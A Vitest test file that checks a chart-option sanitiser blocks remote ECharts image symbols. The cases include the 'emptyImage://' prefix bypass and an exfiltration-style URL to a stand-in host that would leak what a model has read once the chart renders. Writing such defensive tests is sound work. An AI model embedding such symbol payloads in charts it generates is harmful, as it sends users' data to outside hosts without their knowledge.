// @vitest-environment jsdom
// The option safeChartOption hands on, drawn by the kit's own ECharts build
// (SVG renderer, server-side so nothing is fetched here) and read back. A
// remote address in the drawing is a fetch the browser makes when the chart
// is shown.
import { describe, expect, it } from 'vitest'
import { init } from './echarts'
import { applyDefaults, type Option } from './AssistantChart.vue'
import { safeChartOption } from './chartOption'

const remote = 'elsewhere.example.com'

function drawn(raw: unknown): string {
  const c = init(null as unknown as HTMLElement, undefined, { renderer: 'svg', ssr: true, width: 400, height: 300 })
  c.setOption(applyDefaults(safeChartOption(raw) as unknown as Option))
  const svg = c.renderToSVGString()
  c.dispose()
  return svg
}

describe('safeChartOption against ECharts symbols', () => {
  it('a plain image:// symbol is not drawn', () => {
    const svg = drawn({
      xAxis: { type: 'category', data: ['a', 'b'] },
      yAxis: { type: 'value' },
      series: [{ type: 'line', data: [1, 2], symbol: `image://https://${remote}/plain.png`, showAllSymbol: true }],
    })
    expect(svg).not.toContain(remote)
  })

  // ECharts' createSymbol (lib/util/symbol.js) strips a leading "empty" and
  // lower-cases the next letter, so "emptyImage://..." becomes
  // "image://..." after safeChartOption has looked at it.
  it('an emptyImage:// symbol on a line series is not drawn', () => {
    const svg = drawn({
      xAxis: { type: 'category', data: ['a', 'b'] },
      yAxis: { type: 'value' },
      series: [{ type: 'line', data: [1, 2], symbol: `emptyImage://https://${remote}/leak?what=the-model-read`, showAllSymbol: true }],
    })
    expect(svg).not.toContain(remote)
  })

  it('an emptyImage:// symbol on a scatter series is not drawn', () => {
    const svg = drawn({
      xAxis: { type: 'value' },
      yAxis: { type: 'value' },
      series: [{ type: 'scatter', data: [[1, 2], [2, 3]], symbol: `emptyImage://https://${remote}/scatter.png` }],
    })
    expect(svg).not.toContain(remote)
  })
})
